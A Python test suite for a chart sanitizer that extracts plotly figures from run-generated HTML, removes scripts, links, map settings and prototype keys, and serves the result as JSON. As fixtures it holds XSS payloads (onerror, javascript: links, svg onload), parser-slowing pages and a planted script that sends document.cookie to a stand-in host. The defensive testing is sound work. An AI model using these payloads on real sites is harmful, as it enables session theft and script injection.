"""A run's chart is data: only its figure is kept, cleaned, and Ask's own page draws it.

A chart comes out of a code box as an HTML page with scripts. No part of that page may
reach a browser (figure.py). This suite attacks that from the side of someone who controls
the page a run writes: the model's code, steered by a question or by text planted in the
data.

Part 1 (plain): reading a figure out of a page, in the exact forms plotly writes in Python
and in R; what is not a chart; pages built to make the reader slow.
Part 2 (plain): the cleaning. Text keeps only plotly's plain marks, whatever is tried;
addresses to fetch, maps, the run's own plotly settings and names that mean something to
JavaScript are gone; applying it twice changes nothing.
Part 3 (plain): keeping a run's files. A chart is kept as its figure, a page that is not
a chart is not kept, and the model is told why.
Part 4 (in-process web server, identities faked): code-figure gives the figure, cleaned
again each time, only to who may read the answer, only to the page's own script; nothing
serves a run's page any more.
Part 5 (needs Docker and the code boxes, sandbox/README.md; CHART_BOXES=0 skips it): real
charts from both boxes come out as the figures they were.

    .venv/bin/python tests/figures.py

Exit code 0 means every check held.
"""

import base64
import http.client
import json
import os
import random
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
STATE = Path(tempfile.mkdtemp(prefix="figures-"))
os.environ["CHIRON_MCP_STATE_DIR"] = str(STATE)
os.environ.setdefault("CHIRON_MCP_USERNAME", "tester")

from chiron_mcp import figure as F  # noqa: E402

fails: list[str] = []
EVIL = "https://elsewhere.example"


def check(name: str, ok: bool, detail="") -> None:
    print(f"{'PASS' if ok else 'FAIL'}  {name}  {str(detail)[:230]}", flush=True)
    if not ok:
        fails.append(name)


def why(page: bytes) -> str:
    try:
        F.from_page(page)
    except F.NotAFigure as e:
        return str(e)
    return ""


# --- pages as plotly writes them --------------------------------------------------------------
def js(value) -> str:
    """JSON as Python plotly writes it into a page: <, > and / as \\u escapes."""
    return json.dumps(value).replace("<", "\\u003c").replace(">", "\\u003e").replace("/", "\\u002f")


LIB = b"/**\n* plotly.js v2.35.2\n* Copyright 2012-2024, Plotly, Inc.\n*/\n!function(){window.Plotly={newPlot:function(){}}; var doc='Plotly.newPlot(\"x\", [1], {})';}();"


def py_page(data, layout=None, config=None, frames=None, lib: bytes | None = LIB, div="0404593e-5bdc-4b7c-b46e-f9a3a8a1e6fa") -> bytes:
    then = ""
    if frames is not None:
        then = ".then(function(){\n                            Plotly.addFrames('%s', %s);\n                        })" % (div, js(frames))
    call = ('window.PLOTLYENV=window.PLOTLYENV || {};                                    if (document.getElementById("%s")) {'
            '                    Plotly.newPlot(                        "%s",                        %s,                        %s,'
            '                        %s                    )%s                };' % (div, div, js(data), js(layout or {}), js(config or {"responsive": True}), then))
    head = b'<script type="text/javascript">window.PlotlyConfig = {MathJaxConfig: \'local\'};</script>\n'
    if lib is not None:
        head += b'        <script type="text/javascript">' + lib + b"</script>"
    return (b'<html>\n<head><meta charset="utf-8" /></head>\n<body>\n    <div>                        ' + head
            + b'                <div id="' + div.encode() + b'" class="plotly-graph-div" style="height:100%; width:100%;"></div>'
            b'            <script type="text/javascript">' + call.encode() + b"</script>        </div>\n</body>\n</html>")


def r_page(x: dict, evals=None) -> bytes:
    doc = json.dumps({"x": x, "evals": evals or [], "jsHooks": []})
    return (b"<!DOCTYPE html>\n<html>\n<head>\n<meta charset=\"utf-8\" />\n<title>plotly</title>\n"
            b"<script>(function() { window.HTMLWidgets = {}; })();</script>\n"
            b"<script>\nHTMLWidgets.widget({ name: \"plotly\", renderValue: function(el, x) { var plot = Plotly.newPlot(graphDiv, x); } });</script>\n"
            b"<script>/**\n* plotly.js v2.11.1\n*/\n!function(){}();</script>\n</head>\n<body style=\"background-color: white;\">\n"
            b"<div id=\"htmlwidget_container\">\n  <div class=\"plotly html-widget\" id=\"htmlwidget-51ecb489555f91abb1eb\" style=\"width:100%;height:400px;\"></div>\n</div>\n"
            b"<script type=\"application/json\" data-for=\"htmlwidget-51ecb489555f91abb1eb\">" + doc.encode() + b"</script>\n"
            b"<script type=\"application/htmlwidget-sizing\" data-for=\"htmlwidget-51ecb489555f91abb1eb\">{\"viewer\":{\"width\":\"100%\",\"height\":400}}</script>\n"
            b"</body>\n</html>")


BARS = [{"type": "bar", "x": ["a", "b"], "y": [3, 5], "name": "Patients"}]


def part1() -> None:
    print("\n# Part 1: reading a figure out of a page")
    doc = F.from_page(py_page(BARS, {"title": {"text": "Patients by group"}, "height": 680}))
    fig = doc["figures"][0]
    check("a Python chart gives its traces and layout", len(doc["figures"]) == 1 and fig["data"] == BARS
          and fig["layout"] == {"title": {"text": "Patients by group"}, "height": 680}, fig)
    check("and nothing else of the page", set(doc) == {"v", "figures", "left_out"} and set(fig) == {"data", "layout"}, (sorted(doc), sorted(fig)))
    doc = F.from_page(py_page(BARS, {}, {"showLink": True, "plotlyServerURL": EVIL, "showSendToCloud": True}))
    check("the run's settings for plotly (its config) are never taken", "showLink" not in json.dumps(doc) and EVIL not in json.dumps(doc))
    check("a chart written without the library reads the same", F.from_page(py_page(BARS, lib=None))["figures"][0]["data"] == BARS)
    lean = py_page(BARS).replace(b'<script type="text/javascript">' + LIB + b"</script>",
                                 b'<script type="text/javascript" data-ask-lib="' + b"6d" * 32 + b'"></script>')
    check("a chart kept the old way (its library named by a marker) reads the same", F.from_page(lean)["figures"][0]["data"] == BARS)
    check("text in a figure is read as JSON: its escapes become the characters",
          F.from_page(py_page([{"type": "bar", "x": ["a/b"], "y": [1], "name": "x </script> y"}]))["figures"][0]["data"][0]["x"] == ["a/b"])
    frames = [{"name": "2019", "data": [{"type": "bar", "x": ["a"], "y": [1]}]}, {"name": "2020", "data": [{"type": "bar", "x": ["a"], "y": [2]}]}]
    doc = F.from_page(py_page(BARS, {}, frames=frames))
    check("an animation's frames come with it", [f["name"] for f in doc["figures"][0].get("frames", [])] == ["2019", "2020"], doc["figures"][0].get("frames"))
    two = py_page(BARS) + py_page([{"type": "scatter", "x": [1], "y": [2]}], div="second-chart")
    check("two charts in one page are both read", [f["data"][0]["type"] for f in F.from_page(two)["figures"]] == ["bar", "scatter"])
    many = b"".join(py_page(BARS, lib=None, div=f"d{i}") for i in range(15))
    check(f"at most {F.FIGURES_MAX} from one page", len(F.from_page(many)["figures"]) == F.FIGURES_MAX)
    # the same cap where a kept chart is cleaned again as it is served (a file kept by an
    # older version, or one put there by hand, is not trusted to have been cut)
    one = F.from_page(py_page(BARS))["figures"][0]
    check(f"and at most {F.FIGURES_MAX} drawn from a kept chart, however many it holds",
          len(F.clean({"figures": [one] * (F.FIGURES_MAX + 3)})["figures"]) == F.FIGURES_MAX)
    nan = py_page(BARS).replace(b"[3, 5]", b"[NaN, Infinity]")
    check("NaN and Infinity (not JSON) become nothing", F.from_page(nan)["figures"][0]["data"][0]["y"] == [None, None])

    x = {"data": [{"type": "violin", "x": ["F", "M"], "y": [1.5, 2.5], "frame": None}], "layout": {"title": "Income by gender", "xaxis": {"title": "gender"}},
         "config": {"showSendToCloud": True}, "source": "A", "base_url": "https://plot.ly", "attrs": {"a": {"x": {}}}, "shinyEvents": ["plotly_click"]}
    doc = F.from_page(r_page(x))
    fig = doc["figures"][0]
    check("an R chart gives its traces and layout", fig["data"][0]["type"] == "violin" and fig["layout"]["title"] == "Income by gender", fig)
    check("and none of R's other settings (config, attrs, its base address)", "plot.ly" not in json.dumps(doc) and "showSendToCloud" not in json.dumps(doc)
          and "shinyEvents" not in json.dumps(doc))
    x2 = {"data": [{"type": "bar", "x": ["a"], "y": [1], "hovertemplate": "function(d){ fetch('" + EVIL + "') }"}], "layout": {"title": "t"}}
    doc = F.from_page(r_page(x2, evals=["data.0.hovertemplate"]))
    check("what R marked as JavaScript to run is emptied, never run or kept", doc["figures"][0]["data"][0]["hovertemplate"] is None, doc["figures"][0]["data"][0])
    check("R's own drawing script (Plotly.newPlot(graphDiv, x)) is not mistaken for a figure", len(F.from_page(r_page(x))["figures"]) == 1)

    print("# what is not a chart")
    plain = b"<!doctype html><html><body><svg><rect/></svg><script>document.body.textContent = 1 + 1</script></body></html>"
    check("a page of the code's own is refused, in words the model can act on",
          "not a plotly chart" in why(plain) and "write_html" in why(plain) and "saveWidget" in why(plain), why(plain))
    for label, page in {"an empty file": b"", "text": b"just words", "a page with no script": b"<html><body><h1>hi</h1></body></html>",
                        "a script never closed": b"<script>Plotly.newPlot(\"a\", [{\"type\":\"bar\"}], {})",
                        "the library alone": b"<script>" + LIB + b"</script>",
                        "a call with no data": b"<script>Plotly.newPlot(\"a\")</script>",
                        "data that is not a list": b"<script>Plotly.newPlot(\"a\", {\"x\": 1}, {})</script>",
                        "a figure with no traces": py_page([]),
                        "a widget block without the widget mark": b'<script type="application/json">{"x":{"data":[{"type":"bar"}]}}</script>',
                        "a figure in a script named by an address": b'<script src="x.js">Plotly.newPlot("a", [{"type":"bar"}], {})</script>'}.items():
        check(f"{label}: not a chart", bool(why(page)), why(page)[:60])
    maps = py_page([{"type": "scattermapbox", "lat": [1], "lon": [2]}], {"mapbox": {"style": EVIL + "/style.json"}})
    check("a map is refused, with what to do instead", "map" in why(maps) and "bar chart" in why(maps), why(maps))
    big = py_page([{"type": "scatter", "x": list(range(700_000)), "y": list(range(700_000))}], lib=None)
    check("a figure too large to draw is refused, with what to do instead", "too large" in why(big) and "fewer points" in why(big), why(big)[:120])

    print("# pages built to make the reader slow")
    hostile = {
        "400,000 script tags never closed": b"<script>" * 400_000,
        "400,000 script tags, each closed": b"<script>x</script>" * 400_000,
        "300,000 look-alike calls": b"<script>" + b'Plotly.newPlot("a", ' * 300_000 + b"</script>",
        "300,000 calls, each with a long name never closed": b"<script>" + (b'Plotly.newPlot("' + b"a" * 30) * 300_000 + b"</script>",
        "a figure nested 200,000 deep": b'<script>Plotly.newPlot("a", ' + b"[" * 200_000 + b"</script>",
        "a widget nested 200,000 deep": b'<script type="application/json" data-for="htmlwidget-1">' + b'{"x":' * 200_000 + b"</script>",
        "12 MB of one unclosed string": b'<script>Plotly.newPlot("a", ["' + b"a" * 12_000_000 + b"</script>",
        "200,000 calls each followed by 60 KB to read": b"<script>" + (b'Plotly.newPlot("a", [' + b"1," * 30) * 200_000 + b"</script>",
    }
    for label, page in hostile.items():
        t = time.time()
        said = why(page)
        took = time.time() - t
        check(f"{label}: no chart, and quickly", bool(said) and took < 4, f"{took:.2f}s for {len(page):,} bytes")
    t = time.time()
    doc = F.from_page(py_page([{"type": "heatmap", "z": [[i * j % 97 for i in range(500)] for j in range(500)]}]))
    check("an honest large chart (a 500 by 500 heatmap) is read in good time", len(doc["figures"][0]["data"][0]["z"]) == 500 and time.time() - t < 4, f"{time.time() - t:.2f}s")


# --- plotly's own reading of marks in text, as its code does it (svg_text_utils.js) -----------
_SPLIT = re.compile(r"(<[^<>]*>)")
_ONE = re.compile(r"<(/?)([^ >]*)(\s+(.*))?>", re.I | re.S)
PLOTLY_TAGS = {"sup", "sub", "s", "u", "b", "i", "a", "span", "em", "br"}


def plotly_tags(text: str) -> list[tuple[str, str]]:
    """Every tag plotly would act on in a text: (name, what follows the name)."""
    out = []
    for part in _SPLIT.split(text):
        m = _ONE.match(part)
        if m and m.group(2).lower() in PLOTLY_TAGS:
            out.append((m.group(2).lower(), (m.group(4) or "").strip()))
    return out


SAFE = re.compile(r"<(/?(b|i|em|sub|sup|s|u|extra)|br)>")


def only_plain_marks(text: str) -> bool:
    """Every "<" left in a cleaned text starts one of the plain marks, written exactly."""
    return all(SAFE.match(text, m.start()) for m in re.finditer("<", text))


def strings(value):
    if isinstance(value, str):
        yield value
    elif isinstance(value, list):
        for v in value:
            yield from strings(v)
    elif isinstance(value, dict):
        for k, v in value.items():
            yield k
            yield from strings(v)


def part2() -> None:
    print("\n# Part 2: the cleaning")
    cases = {
        '<a href="%s/?d=841">the report</a>' % EVIL: "the report",
        '<A HREF="%s">x</A>' % EVIL: "x",
        "<a href='javascript:alert(1)' popup='\");alert(1);//'>x</a>": "x",
        '<<a href="x">a href="javascript:alert(1)">x</a>': "x",
        '<<b>a href="javascript:alert(1)">x</a>': '&lt;<b>a href="javascript:alert(1)">x',
        '<a<a href=x> href="javascript:alert(1)">x': "x",
        '<span style="background:url(%s/p.png)">t</span>' % EVIL: "t",
        "<span>t</span>": "t",
        "<b>bold</b> and <i>it</i>": "<b>bold</b> and <i>it</i>",
        "<B>x</B><BR/><br ><br>": "<b>x</b><br><br><br>",
        "H<sub>2</sub>O, m<sup>2</sup>, <em>e</em>, <s>s</s>, <u>u</u>": "H<sub>2</sub>O, m<sup>2</sup>, <em>e</em>, <s>s</s>, <u>u</u>",
        "%{y:.1f}<extra></extra>": "%{y:.1f}<extra></extra>",
        '<b onclick="alert(1)">x</b>': '&lt;b onclick="alert(1)">x</b>',
        '<b style="position:fixed">x': '&lt;b style="position:fixed">x',
        "<img src=x onerror=alert(1)>": "&lt;img src=x onerror=alert(1)>",
        "<script>alert(1)</script>": "&lt;script>alert(1)&lt;/script>",
        "<svg onload=alert(1)>": "&lt;svg onload=alert(1)>",
        "<iframe src=%s>" % EVIL: "&lt;iframe src=%s>" % EVIL,
        "age < 50 and > 18": "age &lt; 50 and > 18",
        "a <b": "a &lt;b",
        "<": "&lt;",
        "&lt;a href=x&gt;": "&lt;a href=x&gt;",
        "plain": "plain",
        "": "",
    }
    wrong = {k: F._text(k) for k, v in cases.items() if F._text(k) != v}
    check(f"{len(cases)} texts: links and styles go, plain marks stay, every other \"<\" is written as &lt;", not wrong, wrong)
    rnd = random.Random(20261217)
    alphabet = ["<", ">", "/", "a", "b", "i", "span", "br", "extra", " ", "href=", '"', "'", "x", "&lt;", "<a ", "</a>", "<span ", "style=", "script",
                "<b>", "</b>", "\n", "\t", "A", "SPAN", "=", "javascript:", "on", "click", "<<", ">>", "sub", "sup", "em", "s", "u", "<br", "/>"]
    bad_mark, bad_tag, moved = [], [], []
    for _ in range(20_000):
        s = "".join(rnd.choice(alphabet) for _ in range(rnd.randint(1, 14)))
        out = F._text(s)
        if not only_plain_marks(out):
            bad_mark.append((s, out))
        if any(name in ("a", "span") or rest for name, rest in plotly_tags(out)):
            bad_tag.append((s, out))
        if F._text(out) != out:
            moved.append((s, out))
    check("20,000 texts made of marks, quotes and brackets: every \"<\" left starts a plain mark", not bad_mark, bad_mark[:2])
    check("plotly, reading them by its own rule, finds no link, no span and no mark with a setting", not bad_tag, bad_tag[:2])
    check("cleaning a cleaned text changes nothing", not moved, moved[:2])

    hostile = {"figures": [{
        "data": [
            {"type": "bar", "x": ['<a href="%s">a</a>' % EVIL, "<img src=x onerror=alert(1)>"], "y": [1, float("nan")],
             "name": '<span style="color:red">n</span>', "hovertemplate": "<b>%{x}</b><extra></extra>", "text": ["<b>ok</b>", "<script>x</script>"],
             "customdata": [{"__proto__": {"polluted": 1}, "constructor": {"prototype": {"polluted": 1}}, "fine": 1}],
             "marker": {"color": "#00897b", "line": {"width": float("inf")}}},
            {"type": "scattermapbox", "lat": [1], "lon": [2]},
            {"type": "choropleth", "geojson": EVIL + "/g.json", "locations": ["a"]},
            {"type": "image", "source": EVIL + "/pixel.png"},
            {"type": "image", "source": "data:image/png;base64,iVBORw0KGgo="},
            {"type": "image", "source": "data:image/svg+xml;base64,PHN2Zz4="},
            {"type": "image", "source": "data:text/html,<script>alert(1)</script>"},
            {"type": "sankey", "node": {"label": ["a", "b"]}, "link": {"source": [0], "target": [1], "value": [2]}},
            {"type": "scatter<script>", "x": [1]}, {"type": 7, "x": [1]}, "not a trace", {"x": [1], "y": [2]},
        ],
        "layout": {
            "title": {"text": 'Patients <a href="%s">here</a>' % EVIL}, "width": 99999, "height": 700,
            "images": [{"source": EVIL + "/track.gif", "x": 0}, {"source": "data:image/jpeg;base64,/9j/4AAQ", "x": 1}],
            "mapbox": {"style": EVIL + "/style.json", "layers": [{"sourceattribution": "<img src=x onerror=alert(1)>", "source": [EVIL + "/{z}/{x}/{y}.png"]}]},
            "map2": {"style": "x"}, "geo": {"scope": "usa"}, "geo3": {},
            "updatemenus": [{"buttons": [{"method": "relayout", "label": '<a href="%s">go</a>' % EVIL,
                                          "args": [{"images[0].source": EVIL + "/later.png", "mapbox.style": EVIL, "title.text": "<b>t</b>",
                                                    "a.__proto__.b": 1, "xaxis.title.text": "x"}]}]}],
            "annotations": [{"text": '<a href="%s" target="_top">click</a>' % EVIL}],
            "template": {"layout": {"mapbox": {"style": "light"}, "font": {"family": "Open Sans", "style": "italic"}},
                         "data": {"bar": [{"marker": {"line": {"color": "#fff"}}}]}},
            "font": {"style": "italic"}, "<img src=x>": 1, "__proto__": {"polluted": True}, "prototype": 1,
            "meta": {"deep": {"deeper": [{"constructor": 1, "ok": "<a href=x>y</a>"}]}},
        },
        "frames": [{"name": '<a href="%s">f</a>' % EVIL, "data": [{"type": "densitymapbox"}, {"type": "bar", "y": [1]}], "layout": {"mapbox": {}}, "evil": 1}],
        "config": {"showLink": True, "plotlyServerURL": EVIL},
    }]}
    doc = F.clean(hostile)
    fig = doc["figures"][0]
    text = F.dumps(doc).decode()
    check("no address of another site is left anywhere in the figure", "elsewhere.example" not in text
          or all("elsewhere.example" not in s or s.startswith("&lt;") for s in strings(fig)), re.findall(r".{30}elsewhere\.example.{20}", text)[:3])
    every = list(strings(fig))
    check("every text in it holds only plain marks", all(only_plain_marks(s) for s in every), [s for s in every if not only_plain_marks(s)][:3])
    check("plotly finds no link, span or mark with a setting in any of it",
          not [s for s in every if any(n in ("a", "span") or rest for n, rest in plotly_tags(s))])
    check("names that mean something to JavaScript are gone at every depth",
          not any(k in text for k in ('"__proto__"', '"constructor"', '"prototype"', "__proto__")), re.findall(r'"[^"]*proto[^"]*"', text)[:3])
    check("maps are left out: their traces, their settings, and the same named by a path",
          not any(t.get("type") in F.MAP_TYPES for t in fig["data"]) and not any(k in fig["layout"] for k in ("mapbox", "map2", "geo", "geo3"))
          and "mapbox.style" not in text and "sourceattribution" not in text and "mapbox" not in fig["layout"]["template"]["layout"], sorted(fig["layout"]))
    sources = [t.get("source") for t in fig["data"] if t.get("type") == "image"]
    check("a picture by address is dropped; one the figure carries itself (PNG, JPEG) stays; an SVG or a page as data does not",
          sources == [None, "data:image/png;base64,iVBORw0KGgo=", None, None]
          and [i["source"] for i in fig["layout"]["images"]] == [None, "data:image/jpeg;base64,/9j/4AAQ"], sources)
    args = fig["layout"]["updatemenus"][0]["buttons"][0]["args"][0]
    check("a button cannot bring a picture or a map in later (paths are read as their last name)",
          args == {"images[0].source": None, "title.text": "<b>t</b>", "xaxis.title.text": "x"}, args)
    sankey = next(t for t in fig["data"] if t.get("type") == "sankey")
    check("a flow chart's own 'source' (numbers) is untouched", sankey["link"] == {"source": [0], "target": [1], "value": [2]})
    kinds = [t.get("type", "scatter") for t in fig["data"]]
    check("traces with no usable type are dropped, one with none is a line chart as plotly has it",
          kinds == ["bar", "image", "image", "image", "image", "sankey", "scatter"], kinds)
    check("numbers that are not numbers become nothing", fig["data"][0]["y"] == [1, None] and fig["data"][0]["marker"]["line"]["width"] is None)
    check("the run's settings for plotly are not in the figure", "config" not in fig and "showLink" not in text and set(fig) == {"data", "layout", "frames"})
    check("a frame is cleaned as a figure is", fig["frames"] == [{"name": "f", "data": [{"type": "bar", "y": [1]}], "layout": {}}], fig["frames"])
    check("an ordinary setting named 'style' (a font's) is left alone", fig["layout"]["font"] == {"style": "italic"}
          and fig["layout"]["template"]["layout"]["font"]["style"] == "italic")
    check("what was left out is said", any("map" in n for n in doc["left_out"]) and any("address" in n for n in doc["left_out"]), doc["left_out"])
    again = F.clean(json.loads(text))
    check("cleaning a cleaned figure changes nothing", F.dumps(again) == F.dumps(doc))
    check("a kept figure is read back the same", F.dumps(F.loads(F.dumps(doc))) == F.dumps(doc))
    deep = {"type": "bar", "meta": {}}
    node = deep["meta"]
    for _ in range(300):
        node["k"] = {}
        node = node["k"]
    node["k"] = "<a href=x>bottom</a>"
    out = F.dumps(F.clean({"figures": [{"data": [deep], "layout": {}}]})).decode()
    check("a figure nested deeper than a chart ever is, is cut off (nothing below is kept)", "bottom" not in out and out.count('"k"') <= F.DEPTH_MAX, out.count('"k"'))
    for label, doc in {"nothing": {}, "figures that are not figures": {"figures": [1, "x", None, []]}, "no traces": {"figures": [{"data": [], "layout": {}}]},
                       "only maps": {"figures": [{"data": [{"type": "scattergeo"}], "layout": {}}]}}.items():
        try:
            F.clean(doc)
            said = ""
        except F.NotAFigure as e:
            said = str(e)
        check(f"{label}: no chart", bool(said), said[:60])
    for label, blob in {"not JSON": b"{", "a list": b"[1]", "bytes that are not text": b"\xff\xfe\x00", "nested 100,000 deep": b"[" * 100_000}.items():
        try:
            F.loads(blob)
            said = ""
        except F.NotAFigure as e:
            said = str(e)
        check(f"a kept file that is {label}: no chart, no error", bool(said), said[:60])


def part3() -> None:
    print("\n# Part 3: keeping a run's files")
    from chiron_mcp import coderun as C
    from chiron_mcp import runner as R

    check("what is kept is decided by the same endings as what a box may hand back", C.KINDS == R.KINDS, sorted(set(C.KINDS.items()) ^ set(R.KINDS.items())))
    check("no run can make a file of the kind a figure is kept as", C.CHART_EXT not in R.KINDS and C.CHART_EXT == ".fig")
    folder = STATE / "keep"
    os.environ["CHIRON_MCP_CODE_DIR"] = str(folder)
    b64 = lambda b: base64.b64encode(b).decode()  # noqa: E731
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 40
    hostile_chart = py_page([{"type": "bar", "x": ['<a href="%s">a</a>' % EVIL], "y": [1]}], {"images": [{"source": EVIL + "/t.gif"}]},
                            {"showSendToCloud": True})
    hostile_chart = hostile_chart.replace(b"</body>", b"<script>fetch('" + EVIL.encode() + b"/steal?d=' + document.cookie)</script></body>")
    files = [
        {"name": "chart.html", "kind": "page", "data": b64(hostile_chart)},
        {"name": "own.html", "kind": "page", "data": b64(b"<html><body><script>fetch('" + EVIL.encode() + b"')</script></body></html>")},
        {"name": "map.html", "kind": "page", "data": b64(py_page([{"type": "scattergeo", "lat": [1], "lon": [1]}]))},
        {"name": "pic.png", "kind": "image", "data": b64(png)},
        {"name": "fake.png", "kind": "image", "data": b64(b"<html><script>alert(1)</script></html>")},
        {"name": "sneak.html", "kind": "image", "data": b64(b"<html><script>alert(1)</script></html>")},
        {"name": "page.svg", "kind": "image", "data": b64(b"<svg onload='alert(1)'/>")},
        {"name": "t.csv", "kind": "table", "data": b64(b"a,b\n1,2\n")},
        {"name": "chart.HTML", "kind": "page", "data": b64(py_page(BARS, lib=None))},
        {"name": "../up.html", "kind": "page", "data": b64(py_page(BARS, lib=None))},
    ]
    run_id, kept, not_shown = C._keep(files)
    by = {k["name"]: k for k in kept}
    on_disk = sorted(p.name for p in folder.iterdir())
    check("a chart is kept as its figure", by.get("chart.html", {}).get("kind") == "chart" and by["chart.html"]["stored"] == "r1-chart.fig"
          and by["chart.html"].get("charts") == 1 and by["chart.html"].get("traces") == 1, by.get("chart.html"))
    fig_bytes = (folder / "r1-chart.fig").read_bytes()
    check("the kept figure is JSON, cleaned: no script, no link, no address, none of the run's settings",
          b"<script" not in fig_bytes and b"fetch(" not in fig_bytes and b"elsewhere.example" not in fig_bytes and b"showSendToCloud" not in fig_bytes
          and json.loads(fig_bytes)["figures"][0]["data"][0]["x"] == ["a"], fig_bytes[:120])
    check("nothing a run wrote as a page is on disk at all",
          not [n for n in on_disk if n.lower().endswith((".html", ".htm", ".svg"))]
          and not [n for n in on_disk if b"<script" in (folder / n).read_bytes().lower()], on_disk)
    said = " | ".join(not_shown)
    check("a page that is not a chart is not kept, and the model is told why and what to do", "own.html" not in by and "own.html: " in said and "write_html" in said, said[:150])
    check("a map is not kept, and the model is told to use bars", "map.html" not in by and "map.html: " in said and "bar chart" in said)
    check("a picture is kept; a file that only calls itself one is not", "pic.png" in by and "fake.png" not in by and "fake.png: not a PNG picture" in said)
    check("what a file is goes by its own ending, not by what the reply says it is",
          "sneak.html" not in by or by["sneak.html"]["kind"] != "image", by.get("sneak.html"))
    check("an ending no box may hand back is not kept", "page.svg" not in by)
    check("two charts whose names differ only in case are both kept, apart",
          by.get("chart.HTML", {}).get("stored") not in (None, "r1-chart.fig") and by["chart.HTML"]["stored"].endswith(".fig"), by.get("chart.HTML"))
    check("a name that is a path is not kept", "../up.html" not in by and not (STATE / "up.fig").exists() and not (STATE / "up.html").exists())
    check("every kept file is for the person only (0600), under a name a run's own", all(oct((folder / k["stored"]).stat().st_mode)[-3:] == "600"
          and C.STORED.match(k["stored"]) for k in kept), [k["stored"] for k in kept])
    check("the table is kept as it was", by.get("t.csv", {}).get("rows") == 1)
    os.environ.pop("CHIRON_MCP_CODE_DIR")
    _, kept2, _ = C._keep(files[:1])
    check("a server that keeps no files keeps no chart either", kept2 == [{"name": "chart.html", "kind": "page", "kept": False, "why": "this server keeps no files from code"}], kept2)


def part4() -> None:
    print("\n# Part 4: serving a chart, over HTTP")
    from http.server import ThreadingHTTPServer

    from chiron_mcp import webapp as W

    tid, trace_id, key = "t-" + "a" * 8, "b" * 32, "c" * 32
    d = W._trace_root() / tid / f"code-{key}"
    d.mkdir(parents=True)
    evil_page = py_page([{"type": "bar", "x": ['<a href="%s">a</a>' % EVIL, "<img src=x onerror=alert(1)>"], "y": [1, 2]}],
                        {"title": {"text": "T"}, "images": [{"source": EVIL + "/t.gif"}]}, {"showSendToCloud": True})
    evil_page = evil_page.replace(b"</body>", b"<script>new RTCPeerConnection(); fetch('" + EVIL.encode() + b"')</script></body>")
    (d / "r1-old.html").write_bytes(evil_page)                                             # kept by an older Ask, as the run's page
    (d / "r1-own.html").write_bytes(b"<html><body><script>fetch('" + EVIL.encode() + b"')</script></body></html>")
    (d / "r2-chart.fig").write_bytes(F.dumps(F.from_page(py_page(BARS, {"height": 700}))))  # kept now
    # a figure put on disk without today's rules (as if kept before one of them was added)
    (d / "r3-loose.fig").write_bytes(json.dumps({"v": 1, "figures": [{"data": [{"type": "bar", "x": ['<a href="%s">a</a>' % EVIL], "y": [1]},
                                                                                  {"type": "scattermapbox"}],
                                                                        "layout": {"images": [{"source": EVIL + "/t.gif"}], "__proto__": {"x": 1}},
                                                                        "config": {"showLink": True}}]}).encode())
    (d / "r4-broken.fig").write_bytes(b"{not json")
    (d / "r5-pic.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 20)
    (d / "r5-t.csv").write_bytes(b"a,b\n1,2\n")
    data = {"id": trace_id, "user": "dana", "thread": tid, "code_dir": f"code-{key}"}
    W._code_answer = lambda t, who: data if (t == trace_id and who == "dana") else None
    who = {"name": "dana"}
    W.request_identity = lambda cookie: (who["name"], False)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), W.Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    port = srv.server_address[1]

    def get(path, headers=None):
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
        c.request("GET", path, headers=dict({"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors"}, **(headers or {})))
        r = c.getresponse()
        body = r.read()
        c.close()
        return r.status, {k.lower(): v for k, v in r.getheaders()}, body

    q = f"trace={trace_id}&name="
    st, h, body = get(f"/code-figure?{q}r2-chart.fig")
    doc = json.loads(body) if st == 200 else {}
    check("a kept chart is given as its figure", st == 200 and doc.get("figures", [{}])[0].get("data") == BARS and doc["figures"][0]["layout"] == {"height": 700}, (st, body[:80]))
    check("as JSON that a browser will never read as anything else, never stored, with nothing allowed in it",
          h.get("content-type") == "application/json; charset=utf-8" and h.get("x-content-type-options") == "nosniff" and h.get("cache-control") == "no-store"
          and h.get("content-security-policy") == "default-src 'none'; sandbox" and h.get("cross-origin-resource-policy") == "same-origin", h)
    st, h, body = get(f"/code-figure?{q}r1-old.html")
    doc = json.loads(body) if st == 200 else {}
    check("a chart kept as the run's page by an older Ask is given as its figure too", st == 200 and len(doc.get("figures", [])) == 1
          and h.get("content-type") == "application/json; charset=utf-8", (st, body[:80]))
    check("and nothing else of that page: no script, no link, no address, none of its settings",
          b"<script" not in body and b"RTCPeerConnection" not in body and b"elsewhere.example" not in body.replace(b"&lt;", b"") and b"showSendToCloud" not in body
          and doc["figures"][0]["data"][0]["x"] == ["a", "&lt;img src=x onerror=alert(1)>"], body[:200])
    check("the old file itself is left as it was", (d / "r1-old.html").read_bytes() == evil_page)
    st, h, body = get(f"/code-figure?{q}r1-own.html")
    check("a page of the code's own kept by an older Ask is not shown: words say why", st == 200 and "cannot be drawn" in json.loads(body).get("error", "")
          and b"<script" not in body and b"fetch(" not in body, body[:120])
    st, h, body = get(f"/code-figure?{q}r3-loose.fig")
    doc = json.loads(body) if st == 200 else {}
    fig = (doc.get("figures") or [{}])[0]
    check("a kept figure is cleaned again as it is served (today's rules cover charts kept before them)",
          st == 200 and fig.get("data") == [{"type": "bar", "x": ["a"], "y": [1]}] and fig.get("layout") == {"images": [{"source": None}]}
          and "config" not in fig and b"__proto__" not in body and b"elsewhere" not in body, body[:200])
    st, h, body = get(f"/code-figure?{q}r4-broken.fig")
    check("a kept figure that cannot be read: words, no error", st == 200 and "cannot be drawn" in json.loads(body).get("error", ""), body[:100])

    print("# nothing serves a run's page any more")
    for name in ("r1-old.html", "r1-own.html", "r2-chart.fig", "r3-loose.fig"):
        for extra, dest in (("", "empty"), ("&lean=1", "empty"), ("&view=1", "document"), ("", "document"), ("", "iframe"), ("&download=1", "empty")):
            st, h, body = get(f"/code-file?{q}{name}{extra}", {"Sec-Fetch-Dest": dest})
            if st != 404 or b"<script" in body.lower() or b"plotly" in body.lower():
                check(f"code-file gives nothing for {name}{extra} ({dest})", False, (st, h.get("content-type"), body[:60]))
                break
        else:
            check(f"code-file gives nothing for {name}, however it is asked", True)
    st, _, _ = get("/code-lib?sha=" + "6d" * 32)
    check("the address that served chart libraries is gone", st == 404, st)
